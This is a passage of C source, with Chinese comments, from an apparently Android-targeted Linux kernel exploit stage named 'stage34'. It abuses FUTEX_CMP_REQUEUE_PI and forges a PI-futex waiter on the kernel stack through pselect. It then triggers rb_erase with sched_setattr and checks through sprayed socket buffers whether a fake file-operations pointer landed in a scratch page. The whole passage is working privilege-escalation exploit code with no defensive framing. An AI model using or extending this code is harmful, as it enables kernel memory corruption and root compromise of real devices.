  atomic_store(&g_wrpi_errno, we);

  /* pselect6 栈伪造：一次让整个 waiter(0x50) 全被写好 */
  errno = 0;
  long pr = pselect_call();
  int pe = errno;
  atomic_store(&g_ps_ret, (int)pr);
  atomic_store(&g_ps_errno, pe);
  atomic_store(&g_ps_in0, (long long)g_ps_in_c[0]);
  atomic_store(&g_ps_in1, (long long)g_ps_in_c[1]);
  int ok = (pr >= 0) && (g_ps_in_c[0] == g_ps_in_t[0]) &&
           (g_ps_in_c[1] == g_ps_in_t[1]) && (g_ps_in_c[2] == 0) &&
           (g_ps_in_c[3] == 0) && (g_ps_in_c[4] == 0);
  atomic_store(&g_ps_ok, ok);
  atomic_store(&g_stamp_ready, 1);

  /* 两种模式：
   *  - 默认(loop)：一直 pselect 循环重写整段 waiter 栈（抗中断覆盖），
   *    风险：pselect 内部 zero_fd_set..do_select 重算 res_in 之间 waiter->lock=0。
   *  - STAGE34_SPIN_MODE=1：最后一次 pselect 后纯用户态自旋（无 syscall），
   *    但内核栈期间可能被中断帧覆盖。 */
  int loops = 0;
  if (getenv("STAGE34_SPIN_MODE")) {
    while (!atomic_load(&g_stop_stamp) && !atomic_load(&g_scheduled)) {
      pselect_call();
      loops++;
    }
    atomic_store(&g_stamp_loops, loops);
    if (!atomic_load(&g_scheduled)) {
      pselect_call();
      atomic_store(&g_stamp_done, 1);
      while (!atomic_load(&g_scheduled)) {
        __asm__ __volatile__("yield" ::: "memory");
      }
    }
  } else {
    while (!atomic_load(&g_scheduled)) {
      pselect_call();
      loops++;
    }
    atomic_store(&g_stamp_loops, loops);
  }

  futex_call(&f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  pi_cleanup_self();
  atomic_store(&g_clean_done, 1);
  for (;;) sleep(600);
  return NULL;
}

static void *owner_thread(void *arg) {
  (void)arg;
  pin_to_core(1);
  long r = futex_call(&f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  if (r != 0) {
    LOG("[-] owner: LOCK_PI(target) ret=%ld errno=%d", r, errno);
    return NULL;
  }
  while (!atomic_load(&g_waiter_ready)) usleep(500);
  atomic_store(&g_owner_started, 1);
  for (;;) {
    struct timespec ots;
    /* FUTEX_LOCK_PI 的 timeout 是 CLOCK_REALTIME 绝对时间 */
    clock_gettime(CLOCK_REALTIME, &ots);
    ots.tv_nsec += 300L * 1000 * 1000;
    if (ots.tv_nsec >= 1000000000L) { ots.tv_sec++; ots.tv_nsec -= 1000000000L; }
    errno = 0;
    long rr = futex_call(&f_pi_chain, FUTEX_LOCK_PI, 0, &ots, NULL, 0);
    if (rr == 0) break;
    if (atomic_load(&g_owner_release_req)) break;
  }
  long ur = futex_call(&f_pi_target, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  LOG("[*] owner: UNLOCK_PI(target) ret=%ld errno=%d", ur, errno);
  atomic_store(&g_owner_released, 1);
  for (;;) sleep(600);
  return NULL;
}

/* ===================== oracle：收包读回 payload 页 ===================== */
static int oracle_check(void) {
  int hit = 0;
  size_t cap = SKB_SEND_SIZE * 8;
  unsigned char *buf = malloc(cap);
  if (!buf) return 0;
  for (int p = 0; p < SKB_RECLAIM_PAIRS; p++) {
    size_t total = 0;
    for (;;) {
      if (total >= cap) break;
      ssize_t n = recv(reclaim_sv[p][1], buf + total, cap - total, MSG_DONTWAIT);
      if (n <= 0) break;
      total += (size_t)n;
    }
    if (total == 0) continue;
    size_t nmsg = total / SKB_SEND_SIZE;
    LOG("[*] oracle: pair %d recv %zu bytes (%zu msgs)", p, total, nmsg);
    for (size_t m = 0; m < nmsg; m++) {
      const unsigned char *mb = buf + m * SKB_SEND_SIZE;
      uint64_t v_scratch, v_r, v_l, v_w0r, v_w0pc, v_usage, v_lkowner, v_lk0;
      memcpy(&v_scratch, mb + SCRATCH_OFF, 8);
      memcpy(&v_r, mb + FOPS_OFF + 0x08, 8);
      memcpy(&v_l, mb + FOPS_OFF + 0x10, 8);
      memcpy(&v_w0r, mb + W0_OFF + 0x08, 8);
      memcpy(&v_w0pc, mb + W0_OFF + 0x00, 8);
      memcpy(&v_usage, mb + FAKE_TASK_OFF + TS_USAGE_OFF, 8);
      memcpy(&v_lkowner, mb + LOCK_OFF + RTM_OWNER, 8);
      memcpy(&v_lk0, mb + LOCK_OFF, 8);
      if (m == 0)
        LOG("[*] oracle: pair %d msg0 scratch=%016llx fops+8=%016llx fops+0x10=%016llx w0.right=%016llx usage=%016llx lkowner=%016llx lk0=%016llx",
            p, (unsigned long long)v_scratch, (unsigned long long)v_r, (unsigned long long)v_l,
            (unsigned long long)v_w0r, (unsigned long long)v_usage,
            (unsigned long long)v_lkowner, (unsigned long long)v_lk0);
      if (v_scratch == (uint64_t)fake_fops || v_r == (uint64_t)binwrite_target) {
        LOG("[+] ORACLE HIT pair=%d msg=%zu scratch=%016llx fops+8=%016llx fops+0x10=%016llx",
            p, m, (unsigned long long)v_scratch, (unsigned long long)v_r,
            (unsigned long long)v_l);
        hit = 1;
      }
    }
  }
  free(buf);
  return hit;
}

/* ===================== main ===================== */
int main(int argc, char **argv) {
  (void)argc; (void)argv;
  setvbuf(stdout, NULL, _IONBF, 0);
  setvbuf(stderr, NULL, _IONBF, 0);

  g_t0_ms = now_ms();
  g_logfd = open("/data/local/tmp/stage34.log", O_WRONLY | O_CREAT | O_TRUNC | O_APPEND | O_CLOEXEC, 0644);
  LOG("==== stage34 start ==== uid=%d pid=%d", getuid(), getpid());

  struct rlimit rl;
  if (getrlimit(RLIMIT_NOFILE, &rl) == 0) {
    rl.rlim_cur = rl.rlim_max;
    setrlimit(RLIMIT_NOFILE, &rl);
  }
  if (getrlimit(RLIMIT_NPROC, &rl) == 0) {
    rl.rlim_cur = rl.rlim_max;
    setrlimit(RLIMIT_NPROC, &rl);
  }

  skb_buf = malloc(SKB_SEND_SIZE);
  if (!skb_buf) { LOG("[-] malloc skb_buf failed"); return 1; }

  if (!prepare_kernel_page()) {
    LOG("[-] prepare_kernel_page failed");
    return 2;
  }

  build_pselect_stamp();
  if (getenv("STAGE34_LOCK_PROBE")) {
    g_ps_in_t[0] = 0x1000ULL;   /* 故意非法：链一旦进入必崩 */
    LOG("[!] LOCK_PROBE: waiter->lock forced to 0x1000");
  }
  if (!prepare_stamp_fds()) {
    LOG("[-] prepare_stamp_fds failed");
    return 3;
  }

  f_wait = 0; f_pi_target = 0; f_pi_chain = 0; f_clean = 0;

  pthread_t owner_t, waiter_t;
  if (pthread_create(&owner_t, NULL, owner_thread, NULL) != 0 ||
      pthread_create(&waiter_t, NULL, waiter_thread, NULL) != 0) {
    LOG("[-] pthread_create failed errno=%d", errno);
    return 4;
  }

  for (int i = 0; i < 5000 && (!atomic_load(&g_waiter_waiting) || !atomic_load(&g_owner_started)); i++)
    usleep(1000);
  if (!atomic_load(&g_waiter_waiting) || !atomic_load(&g_owner_started)) {
    LOG("[-] waiter/owner did not arm (waiting=%d started=%d)",
        atomic_load(&g_waiter_waiting), atomic_load(&g_owner_started));
    return 5;
  }
  usleep(200000);
  LOG("[*] pre-requeue: wait=%08x target=%08x chain=%08x", f_wait, f_pi_target, f_pi_chain);

  errno = 0;
  long r1 = syscall(SYS_futex, &f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)(uintptr_t)1, &f_pi_target, 0);
  LOG("[*] first CMP_REQUEUE_PI ret=%ld errno=%d (期望 -1/35 EDEADLK)", r1, errno);

  atomic_store(&g_owner_release_req, 1);
  for (int i = 0; i < 4000 && !atomic_load(&g_owner_released); i++) usleep(1000);
  LOG("[*] owner_released=%d", atomic_load(&g_owner_released));
  usleep(50000);

  uint32_t cmp = *(volatile uint32_t *)&f_wait;
  errno = 0;
  long r2 = syscall(SYS_futex, &f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)(uintptr_t)1, &f_pi_target, cmp);
  LOG("[*] second CMP_REQUEUE_PI cmp=%u ret=%ld errno=%d (期望 1)", cmp, r2, errno);

  for (int i = 0; i < 3000 && !atomic_load(&g_stamp_ready) && !atomic_load(&g_stamp_failed); i++)
    usleep(1000);
  LOG("[*] WRPI ret=%d errno=%d stamp_ready=%d failed=%d waiter_tid=%d",
      atomic_load(&g_wrpi_ret), atomic_load(&g_wrpi_errno), atomic_load(&g_stamp_ready),
      atomic_load(&g_stamp_failed), atomic_load(&g_waiter_tid));
  LOG("[*] pselect ret=%d errno=%d res_in=[%016llx %016llx ...] expect=[%016llx %016llx] ok=%d",
      atomic_load(&g_ps_ret), atomic_load(&g_ps_errno),
      (unsigned long long)atomic_load(&g_ps_in0), (unsigned long long)atomic_load(&g_ps_in1),
      (unsigned long long)g_ps_in_t[0], (unsigned long long)g_ps_in_t[1], atomic_load(&g_ps_ok));

  {
    struct local_sched_attr ga;
    memset(&ga, 0, sizeof(ga));
    errno = 0;
    long gr = syscall(SYS_sched_getattr, atomic_load(&g_waiter_tid), &ga, sizeof(ga), 0);
    LOG("[*] getattr(before): ret=%ld errno=%d policy=%u nice=%d prio=%u",
        gr, errno, ga.sched_policy, ga.sched_nice, ga.sched_priority);
  }

  int no_trigger = getenv("STAGE34_NO_TRIGGER") != NULL;
  if (atomic_load(&g_stamp_ready) && atomic_load(&g_ps_ok) && !no_trigger) {
    if (getenv("STAGE34_SPIN_MODE")) {
      atomic_store(&g_stop_stamp, 1);
      while (!atomic_load(&g_stamp_done)) {
        __asm__ __volatile__("yield" ::: "memory");
      }
    } else {
      usleep(300);   /* 让 pselect loop 处于稳态再触发 */
    }
    struct local_sched_attr attr;
    memset(&attr, 0, sizeof(attr));
    attr.size = sizeof(attr);
    attr.sched_policy = 0;
    attr.sched_nice = 1;
    errno = 0;
    long sr = syscall(__NR_sched_setattr, atomic_load(&g_waiter_tid), &attr, 0);
    LOG("[*] sched_setattr(nice 0->1) ret=%ld errno=%d", sr, errno);
    {
      struct local_sched_attr ga;
      memset(&ga, 0, sizeof(ga));
      errno = 0;
      long gr = syscall(SYS_sched_getattr, atomic_load(&g_waiter_tid), &ga, sizeof(ga), 0);
      LOG("[*] getattr(after): ret=%ld errno=%d policy=%u nice=%d",
          gr, errno, ga.sched_policy, ga.sched_nice);
    }
  } else {
    LOG("[*] skip trigger (stamp_ready=%d ps_ok=%d no_trigger=%d)",
        atomic_load(&g_stamp_ready), atomic_load(&g_ps_ok), no_trigger);
  }
  atomic_store(&g_scheduled, 1);

  for (int i = 0; i < 3000 && !atomic_load(&g_clean_done); i++) usleep(1000);
  LOG("[*] stamp loops=%d clean_done=%d", atomic_load(&g_stamp_loops), atomic_load(&g_clean_done));

  int hit = oracle_check();
  LOG("[%s] stage34 oracle %s", hit ? "+" : "-",
      hit ? "HIT: rb_erase wrote fake_fops into SCRATCH" : "no marker change");

  LOG("==== stage34 end ====");
  if (g_logfd >= 0) close(g_logfd);
  return hit ? 0 : 10;
}
